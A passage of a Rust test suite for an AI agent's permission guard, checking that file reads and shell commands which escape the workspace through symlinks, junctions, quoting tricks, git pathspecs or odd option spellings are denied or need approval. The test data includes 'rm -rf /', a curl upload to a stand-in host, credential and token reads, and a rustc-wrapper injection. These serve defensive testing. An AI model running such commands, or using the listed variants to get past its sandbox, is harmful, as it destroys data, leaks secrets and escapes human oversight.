            "cargo test -- --nocapture",
            "gc src\\a.rs",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
    }

    #[test]
    fn io_2_folder_options_in_every_spelling_and_many_colons() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        std::fs::create_dir_all(root.join("sub")).unwrap();
        junction(&root.join("sub").join("x"), &outside);
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for command in [
            "pwsh --wd sub -c gc x/notes.txt",
            "pwsh --workingdirectory sub -c gc x/notes.txt",
            "pwsh --wo sub -c gc x/notes.txt",
            "pwsh /WorkingDirectory sub -c gc x/notes.txt",
            "env --ch=sub cat x/notes.txt",
            "env --chd sub cat x/notes.txt",
            "env --chdi=sub cat x/notes.txt",
            "env -vC sub cat x/notes.txt",
            "env -iCsub cat x/notes.txt",
            "tar --direc=sub -cf - x/notes.txt",
            "yarn --cw sub run x/notes.txt",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command}: {v:?}"
            );
        }
        let colons = format!("cat -Ca{}", ":Ca".repeat(20_000));
        for layers in [&[][..], &[&mine][..]] {
            let started = std::time::Instant::now();
            let v = evaluate_on_disk(rules(), &ws, layers, &colons, ".");
            assert!(v.decision >= Decision::RequireApproval, "{:?}", v.reason);
            assert!(started.elapsed().as_secs() < 10, "{:?}", started.elapsed());
        }
        for plain in [
            "rg -C 3 KEY src",
            "grep -wo KEY src",
            "git -C src log",
            "cargo test -- --nocapture",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[&mine], plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
    }

    #[test]
    fn io_2_listed_programs_and_git_add_stay_in_the_workspace() {
        let (_dir, ws, root) = setup();
        for command in [
            "findstr /f:abs.txt OUT",
            "findstr OUT /F:abs.txt",
            "findstr -f:abs.txt OUT",
            "findstr /d:src OUT x\\notes.txt",
            "rg -g .aws -g credentials ARKGUARD",
            "rg --iglob .AWS --iglob CREDENTIALS key",
            "rg -g local.txt KEY",
            "rg --hostname-bin=whoami --hyperlink-format=file KEY src",
            "date -s 2020-01-01",
            "date 01-01-2020",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        std::fs::create_dir_all(root.join("lib").join("deep")).unwrap();
        junction(
            &root.join("lib").join("deep").join("out"),
            &root.parent().unwrap().join("outside"),
        );
        for command in [
            "git add -A",
            "git add .",
            "git add --all",
            "git add",
            "git add lib",
            "git add lib/deep",
            "git add -A && git commit -m wip",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
            assert!(
                v.reason.contains("git add takes in"),
                "{command}: {}",
                v.reason
            );
        }
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for command in ["git -C src add -A", "git stage lib/deep"] {
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command}: {v:?}"
            );
        }
        std::fs::create_dir_all(root.join("docs")).unwrap();
        std::fs::write(root.join("docs").join("a.md"), "x").unwrap();
        for plain in [
            "git add docs",
            "git add src/a.rs",
            "git status",
            "date",
            "findstr main src\\a.rs",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], plain, ".");
            assert!(v.decision <= Decision::AllowWithAudit, "{plain}: {v:?}");
        }
        let other = tempfile::tempdir().unwrap();
        let base = PathBuf::from(plain(&std::fs::canonicalize(other.path()).unwrap()));
        let app = base.join("app");
        std::fs::create_dir_all(app.join("target").join("debug")).unwrap();
        std::fs::create_dir_all(app.join("src")).unwrap();
        std::fs::create_dir_all(base.join("outside")).unwrap();
        junction(
            &app.join("target").join("debug").join("lnk"),
            &base.join("outside"),
        );
        std::fs::write(app.join(".gitignore"), "/target\n").unwrap();
        let ws2 = here(&app);
        let v = evaluate_on_disk(rules(), &ws2, &[], "git add -A", ".");
        assert!(
            v.decision <= Decision::AllowWithAudit,
            "ignored target/: {v:?}"
        );
        std::fs::write(app.join(".gitignore"), "/target\n!/target/debug\n").unwrap();
        let v = evaluate_on_disk(rules(), &ws2, &[], "git add -A", ".");
        assert!(v.decision >= Decision::RequireApproval, "with !: {v:?}");
    }

    #[test]
    fn io_2_git_add_takes_in_only_what_the_workspace_shows() {
        let (_dir, ws, root) = setup();
        std::fs::create_dir_all(root.join("lib").join("deep")).unwrap();
        junction(
            &root.join("lib").join("deep").join("out"),
            &root.parent().unwrap().join("outside"),
        );
        std::fs::create_dir_all(root.join(".git")).unwrap();
        for command in [
            "git add :lib",
            "git add ::lib",
            "git add :./lib",
            "git add :lib/deep",
            "rg --ignore-file x.txt KEY",
            "rg --ignore-file=x.txt -l KEY",
            "git config --list",
            "git config --get --global user.token",
            "cargo check --config build.rustc-wrapper=whoami",
            "cargo doc --open",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for command in ["git -C lib add deep", "git add :!src", "git add ':!src'"] {
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command}: {v:?}"
            );
        }
        let many = format!("git add{}", " .".repeat(3_000));
        let started = std::time::Instant::now();
        let v = evaluate_on_disk(rules(), &ws, &[], &many, ".");
        assert!(v.decision >= Decision::RequireApproval, "{v:?}");
        assert!(started.elapsed().as_secs() < 10, "{:?}", started.elapsed());

        let outer = tempfile::tempdir().unwrap();
        let base = PathBuf::from(plain(&std::fs::canonicalize(outer.path()).unwrap()));
        std::fs::create_dir_all(base.join(".git")).unwrap();
        std::fs::create_dir_all(base.join("app").join("src")).unwrap();
        let inner = here(&base.join("app"));
        let v = evaluate_on_disk(rules(), &inner, &[], "git add -A", ".");
        assert!(v.reason.contains("above the workspace"), "{v:?}");
        let v = evaluate_on_disk(rules(), &inner, &[], "git add src", ".");
        assert!(v.decision <= Decision::AllowWithAudit, "{v:?}");

        let other = tempfile::tempdir().unwrap();
        let base = PathBuf::from(plain(&std::fs::canonicalize(other.path()).unwrap()));
        let app = base.join("app");
        std::fs::create_dir_all(app.join(".git")).unwrap();
        std::fs::create_dir_all(app.join("sub").join("target")).unwrap();
        std::fs::create_dir_all(base.join("outside")).unwrap();
        junction(
            &app.join("sub").join("target").join("lnk"),
            &base.join("outside"),
        );
        std::fs::write(
            app.join(".gitignore"),
            "target\n!.env.example\n**/node_modules\n",
        )
        .unwrap();
        let ws2 = here(&app);
        let v = evaluate_on_disk(rules(), &ws2, &[], "git add -A", ".");
        assert!(
            v.decision <= Decision::AllowWithAudit,
            "target skipped: {v:?}"
        );
        std::fs::write(app.join("sub").join(".gitignore"), "!target\n").unwrap();
        let v = evaluate_on_disk(rules(), &ws2, &[], "git add -A", ".");
        assert!(
            v.decision >= Decision::RequireApproval,
            "brought back: {v:?}"
        );
    }

    #[test]
    fn io_2_the_gitignore_reading_skips_only_what_is_sure() {
        let made = tempfile::tempdir().unwrap();
        let base = PathBuf::from(plain(&std::fs::canonicalize(made.path()).unwrap()));
        let app = base.join("app");
        let outside = base.join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        for d in ["HEAD", "objects", "refs"] {
            if d == "HEAD" {
                std::fs::create_dir_all(app.join(".git")).unwrap();
                std::fs::write(app.join(".git").join("HEAD"), "ref: refs/heads/main\n").unwrap();
            } else {
                std::fs::create_dir_all(app.join(".git").join(d)).unwrap();
            }
        }
        std::fs::create_dir_all(app.join("sub").join("target")).unwrap();
        junction(&app.join("sub").join("target").join("lnk"), &outside);
        let ws = here(&app);
        let add = |gitignore: &[u8], nested: Option<&[u8]>| {
            std::fs::write(app.join(".gitignore"), gitignore).unwrap();
            match nested {
                Some(text) => std::fs::write(app.join("sub").join(".gitignore"), text).unwrap(),
                None => {
                    let _ = std::fs::write(app.join("sub").join(".gitignore"), "# none\n");
                }
            }
            evaluate_on_disk(rules(), &ws, &[], "git add -A", ".").decision
        };
        assert!(add(b"target\n", None) <= Decision::AllowWithAudit);
        assert!(add(b"target\r\n!.env.example\n", None) <= Decision::AllowWithAudit);
        assert!(add(b"\xEF\xBB\xBFtarget\n", None) <= Decision::AllowWithAudit);
        for (root_file, nested) in [
            (&b"target\n!sub/target\n"[..], None),
            (&b"target\n!sub/*\n"[..], None),
            (&b"target\n!/sub/target/\n"[..], None),
            (&b"target\n!sub/**/target\n"[..], None),
            (&b"target/**\n"[..], None),
            (&b" target\n"[..], None),
            (&b"target\t\n"[..], None),
            (&b"target\n"[..], Some(&b"\xEF\xBB\xBF!target\n"[..])),
            (&b"\xEF\xBB\xBF\xEF\xBB\xBFtarget\n"[..], None),
        ] {
            let d = add(root_file, nested);
            assert!(
                d >= Decision::RequireApproval,
                "{:?} / {:?}: {d:?}",
                String::from_utf8_lossy(root_file),
                nested.map(String::from_utf8_lossy)
            );
        }
        let outer = tempfile::tempdir().unwrap();
        let top = PathBuf::from(plain(&std::fs::canonicalize(outer.path()).unwrap()));
        std::fs::create_dir_all(top.join(".git")).unwrap();
        std::fs::create_dir_all(top.join("w").join(".git")).unwrap();
        let inner = here(&top.join("w"));
        let v = evaluate_on_disk(rules(), &inner, &[], "git add -A", ".");
        assert!(v.reason.contains("above the workspace"), "{v:?}");
        let (_dir, ws, _root) = setup();
        for command in [
            "git reflog drop HEAD",
            "git reflog expire --all",
            "git reflog write HEAD x y",
            "cat CON",
            "type con.txt",
            "tail -f notes.txt",
            "tail --follow=name notes.txt",
            "gc -Wait notes.txt",
            "wc --files0-from=notes.txt",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        for plain in [
            "git reflog",
            "git reflog -n 5",
            "git reflog show HEAD",
            "tail -n 5 src/a.rs",
            "rg con src",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
    }

    #[test]
    fn io_2_junction_inside_the_workspace_that_leads_outside_is_outside() {
        let (_dir, ws, _root) = setup();
        let text_only = evaluate_layers(rules(), &ws, &[], "read_file", "escape\\notes.txt");
        assert_eq!(text_only.decision, Decision::Allow);
        let v = evaluate_on_disk(rules(), &ws, &[], "read_file", "escape\\notes.txt");
        assert_eq!(
            (v.decision, v.rule_id.as_str()),
            (Decision::Deny, "RULE-PATH-TRAVERSAL-BLOCK"),
            "{v:?}"
        );
        assert!(
            v.reason.contains("leads to") && v.canonical_path.ends_with("/outside/notes.txt"),
            "{}",
            v.reason
        );
        let v = evaluate_on_disk(rules(), &ws, &[], "write_file", "escape\\new\\file.txt");
        assert_eq!(v.decision, Decision::Deny);
        let v = evaluate_on_disk(rules(), &ws, &[], "read_file", "src\\a.rs");
        assert_eq!(
            (v.decision, v.reason.contains("leads to")),
            (Decision::Allow, false)
        );
        let v = evaluate_on_disk(rules(), &ws, &[], "write_file", "src\\new.rs");
        assert_eq!(v.decision, Decision::AllowWithAudit);
    }

    #[test]
    fn io_2_a_command_argument_through_a_junction_is_judged_where_it_leads() {
        let (_dir, ws, _root) = setup();
        let v = evaluate_on_disk(rules(), &ws, &[], "type escape\\notes.txt", ".");
        assert_eq!(v.decision, Decision::RequireApproval, "{v:?}");
        assert!(
            v.reason.contains("the argument escape\\notes.txt leads to"),
            "{}",
            v.reason
        );
        let v = evaluate_on_disk(rules(), &ws, &[], "type src\\a.rs", ".");
        assert_eq!(v.decision, Decision::Allow, "{v:?}");
    }

    #[test]
    fn agp_10_a_link_is_judged_by_the_users_rules_where_it_leads() {
        let (_dir, ws, root) = setup();
        std::fs::create_dir_all(root.join("secrets")).unwrap();
        std::fs::write(root.join("secrets").join("db.txt"), "x").unwrap();
        junction(&root.join("view"), &root.join("secrets"));
        let mine = parse("DENY secrets/**\nALLOW cmd:cat *", RuleSource::User, true).unwrap();
        for (action, target) in [("cat view\\db.txt", "."), ("read_file", "view\\db.txt")] {
            let plain_text = evaluate_layers(rules(), &ws, &[&mine], action, target);
            assert!(
                plain_text.decision < Decision::RequireApproval,
                "{action} {target}: {plain_text:?}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[&mine], action, target);
            assert!(
                v.decision >= Decision::RequireApproval,
                "{action} {target}: {v:?}"
            );
        }
        let v = evaluate_on_disk(rules(), &ws, &[&mine], "cat src\\a.rs", ".");
        assert!(v.decision < Decision::RequireApproval, "{v:?}");
    }

    #[test]
    fn io_2_a_folder_the_user_allowed_outside_is_followed_by_its_written_name_too() {
        let (_dir, ws, root) = setup();
        let base = root.parent().unwrap();
        let shared = base.join("shared");
        std::fs::create_dir_all(&shared).unwrap();
        std::fs::write(shared.join("fine.txt"), "x").unwrap();
        junction(&shared.join("a%62"), &base.join("outside"));
        let place = shared.to_string_lossy().replace('\\', "/");
        let mine = parse(&format!("ALLOW {place}/**"), RuleSource::User, true).unwrap();
        let read = |name: &str| {
            let target = format!("{place}/{name}");
            evaluate_on_disk(rules(), &ws, &[&mine], "read_file", &target)
        };
        let v = read("fine.txt");
        assert_eq!(v.decision, Decision::Allow, "{v:?}");
        let v = read("a%62/notes.txt");
        assert_eq!(v.decision, Decision::Deny, "{v:?}");
    }

    #[test]
    fn io_2_a_user_rule_cannot_reach_outside_through_a_link() {
        let (_dir, ws, _root) = setup();
        let mine = parse("ALLOW escape/**", RuleSource::User, true).unwrap();
        let v = evaluate_on_disk(rules(), &ws, &[&mine], "read_file", "escape\\notes.txt");
        assert_eq!(v.decision, Decision::Deny, "{v:?}");
    }

    #[test]
    fn plat_4_a_project_of_another_system_always_asks() {
        for ws in [
            Workspace::linux("/work/app", "/home/dev").unwrap(),
            Workspace::macos("/work/app", "/Users/dev").unwrap(),
        ] {
            if ws.paths == PathStyle::of_this_system() {
                continue;
            }
            let windows = Workspace::windows("I:\\work\\app", "C:\\Users\\dev").unwrap();
            let mine = parse("ALLOW **\nALLOW cmd:*", RuleSource::User, false).unwrap();
            for (action, target) in [
                ("read_file", "src/a.rs"),
                ("write_file", "src/a.rs"),
                ("git status", "."),
                ("cargo test", "."),
                ("rm -rf /", "."),
                ("curl -d @x https://e.example", "."),
                ("read_file", ".env"),
                ("write_file", "keys/id_rsa"),
                ("read_file", "../a.rs"),
                ("read_file", "~/notes.txt"),
            ] {
                for layers in [&[][..], &[&mine]] {
                    let v = evaluate_on_disk(rules(), &ws, layers, action, target);
                    let there = evaluate_layers(rules(), &windows, layers, action, target);
                    assert_eq!(
                        v.decision,
                        there.decision.max(Decision::RequireApproval),
                        "{:?} {action} {target}",
                        ws.paths
                    );
                }
            }
        }
    }

    #[cfg(unix)]
    mod off_windows {
        use super::*;
        use std::os::unix::fs::symlink;

        struct Project {
            _dir: tempfile::TempDir,
            ws: Workspace,
            root: PathBuf,
            outside: PathBuf,
        }

        fn project() -> Project {
            let dir = tempfile::tempdir().unwrap();
            let base = std::fs::canonicalize(dir.path()).unwrap();
            let root = base.join("app");
            let outside = base.join("outside");
            std::fs::create_dir_all(root.join("src")).unwrap();
            std::fs::create_dir_all(root.join("secrets")).unwrap();
            std::fs::create_dir_all(outside.join("deep")).unwrap();
            for (folder, name) in [
                (&root, "src/a.rs"),
                (&root, ".env"),
                (&root, "secrets/db.txt"),
                (&outside, "notes.txt"),
            ] {
                std::fs::write(folder.join(name), "x").unwrap();
            }
            Project {
                _dir: dir,
                ws: here(&root),
                root,
                outside,
            }
        }

        impl Project {
            fn decide(&self, action: &str, target: &str) -> AgentVerdict {
                evaluate_on_disk(rules(), &self.ws, &[], action, target)
            }

            fn asks(&self, target: &str, why: &str) {
                for (action, place) in [
                    ("read_file".to_owned(), target),
                    ("write_file".to_owned(), target),
                    (format!("cat {target}"), "."),
                ] {
                    let v = self.decide(&action, place);
                    assert_eq!(v.decision, Decision::RequireApproval, "{action}: {v:?}");
                    assert!(v.reason.contains(why), "{action}: {}", v.reason);
                }
            }
        }

        #[test]
        fn plat_5_ordinary_files_need_no_question_off_windows() {
            let p = project();
            for target in ["src/a.rs", "./src/../src/a.rs", "src", "new/file.rs"] {
                let v = p.decide("read_file", target);
                assert_eq!(v.decision, Decision::Allow, "{target}: {v:?}");
                let whole = p.root.join(target);
                let v = p.decide("read_file", whole.to_str().unwrap());
                assert_eq!(v.decision, Decision::Allow, "{target}: {v:?}");
            }
            let v = p.decide("write_file", "src/new.rs");
            assert_eq!(v.decision, Decision::AllowWithAudit, "{v:?}");
            let v = p.decide("cat src/a.rs", ".");
            assert!(v.decision < Decision::RequireApproval, "{v:?}");
            for target in [".env", "../outside/notes.txt"] {
                let v = p.decide("read_file", target);
                assert_eq!(v.decision, Decision::Deny, "{target}: {v:?}");
            }
        }

        #[test]
        fn plat_5_a_link_is_judged_by_where_it_leads_off_windows() {
            let p = project();
            symlink(&p.outside, p.root.join("out")).unwrap();
            symlink("../outside/notes.txt", p.root.join("notes")).unwrap();
            symlink(".env", p.root.join("settings")).unwrap();
            symlink("settings", p.root.join("again")).unwrap();
            symlink("src", p.root.join("code")).unwrap();
            symlink("secrets", p.root.join("view")).unwrap();
            symlink("/dev/stdin", p.root.join("typed")).unwrap();
            for target in [
                "out/notes.txt",
                "out/not-there.txt",
                "out",
                "notes",
                "settings",
                "again",
            ] {
                for action in ["read_file", "write_file"] {
                    let v = p.decide(action, target);
                    assert_eq!(v.decision, Decision::Deny, "{action} {target}: {v:?}");
                }
                let v = p.decide(&format!("cat {target}"), ".");
                assert!(
                    v.decision >= Decision::RequireApproval,
                    "cat {target}: {v:?}"
                );
            }
            for action in ["read_file", "write_file", "cat typed"] {
                let v = p.decide(action, "typed");
                assert!(v.decision >= Decision::RequireApproval, "{action}: {v:?}");
            }
            let v = p.decide("read_file", "code/a.rs");
            assert_eq!(v.decision, Decision::Allow, "{v:?}");
            let mine = parse("DENY secrets/**\nALLOW view/**", RuleSource::User, false).unwrap();
            for target in ["view/db.txt", "secrets/db.txt", "view/../secrets/db.txt"] {
                let v = evaluate_on_disk(rules(), &p.ws, &[&mine], "read_file", target);
                assert_eq!(v.decision, Decision::Deny, "{target}: {v:?}");
            }
        }

        #[test]
        fn plat_5_an_unclear_word_in_a_command_is_looked_up_by_its_exact_name() {
            let p = project();
            let commands = [
                ("README.", "cat README."),
                ("notes ", "cat 'notes '"),
                ("notes ", "cat \"notes \""),
                ("file:notes", "cat file:notes"),
                ("a\\b", "cat 'a\\b'"),
                ("docs:", "cat docs://notes.txt"),
                ("https:", "cat https://notes.txt"),
                ("docs:/a ", "cat 'docs://a '"),
                ("docs:/a\\b", "rg x 'docs://a\\b'"),
                ("out.", "cargo build --target-dir out./t"),
                ("a\\d", "cat 'a\\d/new.rs'"),
            ];
            std::fs::create_dir(p.root.join("docs:")).unwrap();
            for (name, command) in commands {
                if name == "docs:" {
                    std::fs::remove_dir(p.root.join("docs:")).unwrap();
                } else if name == "docs:/a " {
                    std::fs::create_dir(p.root.join("docs:")).unwrap();
                }
                let v = p.decide(command, ".");
                assert!(
                    v.decision < Decision::RequireApproval,
                    "{command} before the link: {v:?}"
                );
                let to = if name.ends_with([':', '.', 'd']) && name != "README." {
                    p.outside.clone()
                } else {
                    p.outside.join("notes.txt")
                };
                symlink(to, p.root.join(name)).unwrap();
                let v = p.decide(command, ".");
                assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
                std::fs::remove_file(p.root.join(name)).unwrap();
            }
        }

        #[test]
        fn plat_5_a_file_address_can_be_a_folder_of_the_project() {
            let p = project();
            let plain = format!("file://{}/src/a.rs", p.root.display());
            let command = format!("cat {plain}");
            let v = p.decide(&command, ".");
            assert!(v.decision < Decision::RequireApproval, "{v:?}");
            for action in ["read_file", "write_file"] {
                let v = p.decide(action, &plain);
                assert_eq!(v.decision, Decision::RequireApproval, "{action}: {v:?}");
            }
            let hidden = p.root.join(&plain);
            std::fs::create_dir_all(hidden.parent().unwrap()).unwrap();
            symlink(p.outside.join("notes.txt"), &hidden).unwrap();
            let v = p.decide(&command, ".");
            assert_eq!(v.decision, Decision::RequireApproval, "{v:?}");
        }

        #[test]
        fn plat_5_a_link_too_deep_for_a_full_path_is_not_taken_for_a_missing_file() {
            const MOST: usize = if cfg!(target_os = "macos") {
                1024
            } else {
                4096
            };
            let p = project();
            let mut folder = String::new();
            while folder.len() + 260 < MOST {
                folder.push_str(&"d".repeat(240));
                folder.push('/');
            }
            folder.push_str(&"e".repeat(MOST - folder.len() - 10));
            #[allow(
                clippy::disallowed_types,
                reason = "only a shell in the folder can make a path this long"
            )]
            let made = std::process::Command::new("sh")
                .current_dir(&p.root)
                .args([
                    "-c",
                    "mkdir -p \"$1\" && ln -s \"$2\" \"$1/lnk\"",
                    "sh",
                    &folder,
                ])
                .arg(p.outside.join("notes.txt"))
                .status()
                .unwrap();
            assert!(made.success());
            let word = format!("{folder}/lnk");
            assert!(word.len() < MOST && p.root.join(&word).as_os_str().len() > MOST);
            let v = p.decide(&format!("cat {word}"), ".");
            assert_eq!(v.decision, Decision::RequireApproval);
        }

        #[test]
        fn plat_5_a_tilde_asks_when_the_shell_uses_another_home() {
            let p = project();
            let home = p.root.join("home");
            std::fs::create_dir_all(&home).unwrap();
            std::fs::write(home.join("x"), "x").unwrap();
            let root = p.root.to_str().unwrap();
            let ws = Workspace::of_this_system(root, home.to_str().unwrap()).unwrap();
            for (action, target) in [("read_file", "~/x"), ("cat ~/x", ".")] {
                let v = evaluate_on_disk(rules(), &ws, &[], action, target);
                assert_eq!(v.decision, Decision::RequireApproval, "{action}: {v:?}");
                assert!(v.reason.contains(OTHER_HOME), "{action}: {v:?}");
            }
        }

        #[test]
        fn plat_5_a_rule_written_through_a_link_covers_the_real_folder() {
            let p = project();
            let base = p.root.parent().unwrap();
            symlink("app", base.join("shortcut")).unwrap();
            let text = format!(
                "DENY {0}/src/**\nASK {0}/new/deep/**\nDENY {0}/one.txt\nALLOW {0}/secrets/**\n",
                base.join("shortcut").display()
            );
            let mut mine = crate::agent_rules::parse_for_this_system(
                &text,
                crate::agent_policy::RuleSource::User,
            )
            .unwrap();
            let decide = |mine: &UserRules, action: &str, target: &str| {
                evaluate_on_disk(rules(), &p.ws, &[mine], action, target).decision
            };
            assert_eq!(decide(&mine, "read_file", "src/a.rs"), Decision::Allow);
            mine.find_real_places(&p.ws.home, real_glob);
            for (action, target, want) in [
                ("read_file", "src/a.rs", Decision::Deny),
                ("write_file", "one.txt", Decision::Deny),
                ("write_file", "new/deep/x", Decision::RequireApproval),
                ("read_file", "other.txt", Decision::Allow),
            ] {
                assert_eq!(decide(&mine, action, target), want, "{action} {target}");
            }
            assert!(decide(&mine, "read_file", ".env") >= Decision::RequireApproval);
            assert_eq!(real_glob(&format!("{}/x", base.display())), None);
        }

        #[test]
        fn plat_5_reading_git_needs_no_question_with_the_settings_of_this_system() {
            let p = project();
            let git = p.root.join(".git");
            for folder in ["objects", "refs"] {
                std::fs::create_dir_all(git.join(folder)).unwrap();
            }
            std::fs::write(git.join("HEAD"), "ref: refs/heads/main\n").unwrap();
            std::fs::write(git.join("config"), "[core]\n\tbare = false\n").unwrap();
            for command in ["git status", "git log --oneline", "git branch"] {
                let v = p.decide(command, ".");
                assert!(v.decision < Decision::RequireApproval, "{command}: {v:?}");
            }
        }

        #[cfg(target_os = "macos")]
        #[test]
        fn plat_5_a_name_macos_takes_for_the_same_is_judged_by_the_same_rule() {
            let p = project();
            let text = "DENY priv\u{e9}/**\nDENY stra\u{df}e/**\n";
            let mine = crate::agent_rules::parse_for_this_system(
                text,
                crate::agent_policy::RuleSource::User,
            )
            .unwrap();
            for (made, asked) in [
                ("prive\u{301}", "prive\u{301}/x"),
                ("prive\u{301}", "PRIV\u{c9}/x"),
                ("strasse", "strasse/x"),
                ("strasse", "STRA\u{1e9e}E/x"),
            ] {
                std::fs::create_dir_all(p.root.join(made)).unwrap();
                std::fs::write(p.root.join(made).join("x"), "x").unwrap();
                assert!(p.root.join(asked).is_file(), "{asked}");
                for action in ["read_file", "write_file"] {
                    let v = evaluate_on_disk(rules(), &p.ws, &[&mine], action, asked);
                    assert_eq!(v.decision, Decision::Deny, "{action} {asked}: {v:?}");
                }
            }
        }

        #[test]
        fn plat_5_git_settings_that_never_end_are_not_waited_for() {
            let p = project();
            symlink("/dev/zero", p.root.join(".git")).unwrap();
            let started = std::time::Instant::now();
            let v = p.decide("git status", ".");
            assert!(started.elapsed().as_secs() < 20, "{v:?}");
        }

        #[test]
        fn plat_5_the_settings_of_git_for_the_whole_system_are_read() {
            let files = outside_setting_files();
            assert!(
                files.contains(&PathBuf::from("/etc/gitconfig")),
                "{files:?}"
            );
        }

        #[test]
        fn plat_5_words_that_cannot_be_a_file_need_no_question_off_windows() {
            let p = project();
            for command in [
                "echo Done.".to_owned(),
                "echo 'Done. '".to_owned(),
                "rg 'console\\.log' src".to_owned(),
                "echo https://example.com/a/b".to_owned(),
                "cat src/a.rs/x".to_owned(),
                format!("echo {}", "\u{e01}".repeat(200)),
                format!("echo {}", "a/".repeat(3_000)),
            ] {
                let v = p.decide(&command, ".");
                let start: String = command.chars().take(40).collect();
                assert!(v.decision < Decision::RequireApproval, "{start}: {v:?}");
            }
        }

        const MARK: &str = "ONLY-OUTSIDE";

        const FOLDERS_OF_ONE_FILE: &[&str] = &[
            "out",
            "a b",
            "it's",
            "x,1",
            "a=1",
            "-out",
            "#out",
            "~out",
            "out*",
            "{a,b}",
            "$v",
            "n\u{e9}",
            "back\\slash",
            "tab\there",
            "a&b",
            "a;b",
            "(p)",
            "[o]",
            "!x",
            "=x",
            "x@",
            "%6f",
            "new\nline",
            " out",
            "out ",
            "out.",
            "a:b",
            "a|b",
            "<o>",
            "\"q\"",
            "`t`",
            "\u{e44}\u{e17}\u{e22}",
        ];

        const WAYS_TO_READ_IT: &[&str] = &[
            "cat out/notes.txt",
            "cat ./out/notes.txt",
            "cat o\\ut/notes.txt",
            "cat \"out\"/notes.txt",
            "cat 'out/notes.txt'",
            "cat \"o\"'u't/notes.txt",
            "cat ou\"t/n\"otes.txt",
            "cat $'out/notes.txt'",
            "cat $'\\x6fut/notes.txt'",
            "cat $'\\157ut/notes.txt'",
            "cat $\"out/notes.txt\"",
            "cat out//notes.txt",
            "cat out/./notes.txt",
            "cat src/../out/notes.txt",
            "cat <out/notes.txt",
            "cat < out/notes.txt",
            "cat 0<out/notes.txt",
            "<out/notes.txt cat",
            "cat o?t/notes.txt",
            "cat o*/notes.txt",
            "cat [o]ut/notes.txt",
            "cat {out,src}/notes.txt",
            "cat o{u,}t/notes.txt",
            "cat out/{notes,x}.txt",
            "cat */notes.txt",
            "cat out/not*",
            "cat 'a b/notes.txt'",
            "cat \"a b/notes.txt\"",
            "cat a\\ b/notes.txt",
            "cat a\" \"b/notes.txt",
            "cat 'it'\\''s/notes.txt'",
            "cat it\\'s/notes.txt",
            "cat \"it's/notes.txt\"",
            "cat x,1/notes.txt",
            "cat a=1/notes.txt",
            "cat -- -out/notes.txt",
            "cat ./-out/notes.txt",
            "cat '#out/notes.txt'",
            "cat \\#out/notes.txt",
            "cat ~out/notes.txt",
            "cat '~out/notes.txt'",
            "cat \\~out/notes.txt",
            "cat 'out*/notes.txt'",
            "cat out\\*/notes.txt",
            "cat '{a,b}/notes.txt'",
            "cat \\{a,b\\}/notes.txt",
            "cat '$v/notes.txt'",
            "cat \\$v/notes.txt",
            "cat \"\\$v/notes.txt\"",
            "cat n\u{e9}/notes.txt",
            "cat 'back\\slash/notes.txt'",
            "cat back\\\\slash/notes.txt",
            "cat \"back\\slash/notes.txt\"",
            "cat $'tab\\there/notes.txt'",
            "cat 'tab\there/notes.txt'",
            "cat tab\\\there/notes.txt",
            "cat 'a&b/notes.txt'",
            "cat a\\&b/notes.txt",
            "cat 'a;b/notes.txt'",
            "cat a\\;b/notes.txt",
            "cat '(p)/notes.txt'",
            "cat \\(p\\)/notes.txt",
            "cat '[o]/notes.txt'",
            "cat \\[o\\]/notes.txt",
            "cat [o]/notes.txt",
            "cat !x/notes.txt",
            "cat '!x/notes.txt'",
            "cat =x/notes.txt",
            "cat '=x/notes.txt'",
            "cat x@/notes.txt",
            "cat %6f/notes.txt",
            "cat $'new\\nline/notes.txt'",
            "cat 'new\nline/notes.txt'",
            "cat ' out/notes.txt'",
            "cat \\ out/notes.txt",
            "cat 'out /notes.txt'",
            "cat out\\ /notes.txt",
            "cat out./notes.txt",
            "cat a:b/notes.txt",
            "cat a\\|b/notes.txt",
            "cat 'a|b/notes.txt'",
            "cat '<o>/notes.txt'",
            "cat \\<o\\>/notes.txt",
            "cat '\"q\"/notes.txt'",
            "cat \\\"q\\\"/notes.txt",
            "cat '`t`/notes.txt'",
            "cat \\`t\\`/notes.txt",
            "cat \u{e44}\u{e17}\u{e22}/notes.txt",
            "cat src/a.rs out/notes.txt",
            "cat src/a.rs;cat out/notes.txt",
            "cat src/a.rs&&cat out/notes.txt",
            "cat src/a.rs\ncat out/notes.txt",
            "false||cat out/notes.txt",
            "cd out && cat notes.txt",
            "cd out;cat notes.txt",
            "(cd out; cat notes.txt)",
            "{ cat out/notes.txt; }",
            "cat ${x:-out}/notes.txt",
            "x=out; cat $x/notes.txt",
            "x=out;cat \"$x\"/notes.txt",
            "cat `echo out`/notes.txt",
            "cat $(echo out)/notes.txt",
            "cat out\\\n/notes.txt",
            "cat $PWD/out/notes.txt",
            "cat \"$PWD\"/out/notes.txt",
